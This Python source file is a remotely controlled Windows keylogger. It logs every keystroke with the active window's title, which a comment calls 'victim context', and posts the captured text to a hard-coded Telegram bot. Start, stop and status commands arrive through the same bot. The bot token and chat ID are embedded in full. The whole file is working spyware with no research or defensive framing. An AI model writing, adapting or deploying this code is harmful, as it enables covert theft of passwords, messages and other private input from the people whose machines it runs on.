import threading
import time
from pynput import keyboard
import requests
import logging
import win32gui  

# Telegram bot token and chat ID
BOT_TOKEN = '8276625612:AAFZCUf0CsqQFGyrOJm06ZoKepgDnlyWqi4'
CHAT_ID = '5499676583'

# Global flag to control keylogging
keylogging_active = False
log_buffer = ""

# Configure logging to suppress pynput warnings
logging.getLogger('pynput').setLevel(logging.CRITICAL)

def get_active_window_title():
    """Return the title of the currently active window."""
    try:
        window = win32gui.GetForegroundWindow()
        title = win32gui.GetWindowText(window)
        return title if title else "Unknown Window"
    except:
        return "Unknown Window"

def send_telegram_message(message):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {
        'chat_id': CHAT_ID,
        'text': message
    }
    try:
        requests.post(url, data=payload)
    except Exception as e:
        print(f"Failed to send message: {e}")

def on_press(key):
    global log_buffer, keylogging_active
    if not keylogging_active:
        return

    # Get victim context (active window name)
    current_window = get_active_window_title()

    try:
        log_buffer += f"[{current_window}] {key.char}"
    except AttributeError:
        log_buffer += f"[{current_window}] [{key.name}]"

    # Send message every 50 characters or on Enter key
    if len(log_buffer) >= 50 or key == keyboard.Key.enter:
        send_telegram_message(log_buffer)
        log_buffer = ""


def on_release(key):
    # Optionally, stop keylogger on ESC key press locally
    if key == keyboard.Key.esc:
        send_telegram_message("Keylogger stopped by local ESC key.")
        return False

def start_keylogger():
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

def get_updates(offset=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
    params = {'timeout': 100, 'offset': offset}
    try:
        response = requests.get(url, params=params)
        return response.json()
    except Exception as e:
        print(f"Failed to get updates: {e}")
        return None

def telegram_bot():
    global keylogging_active
    update_id = None
    while True:
        updates = get_updates(update_id)
        if updates and 'result' in updates:
            for item in updates['result']:
                update_id = item['update_id'] + 1
                message = item.get('message')
                if not message:
                    continue
                chat_id = message['chat']['id']
                text = message.get('text', '')

                if chat_id != int(CHAT_ID):
                    # Ignore messages from other users
                    continue

                if text == '/start':
                    if not keylogging_active:
                        keylogging_active = True
                        send_telegram_message("Keylogger started.")
                    else:
                        send_telegram_message("Keylogger is already running.")
                elif text == '/stop':
                    if keylogging_active:
                        keylogging_active = False
                        send_telegram_message("Keylogger stopped.")
                    else:
                        send_telegram_message("Keylogger is not running.")
                elif text == '/status':
                    status = "running" if keylogging_active else "stopped"
                    send_telegram_message(f"Keylogger is currently {status}.")
                else:
                    send_telegram_message("Unknown command. Use /start, /stop, or /status.")
        time.sleep(1)

if __name__ == "__main__":
    # Run the Telegram bot listener in a separate thread
    bot_thread = threading.Thread(target=telegram_bot, daemon=True)
    bot_thread.start()

    # Run the keylogger in the main thread
    start_keylogger()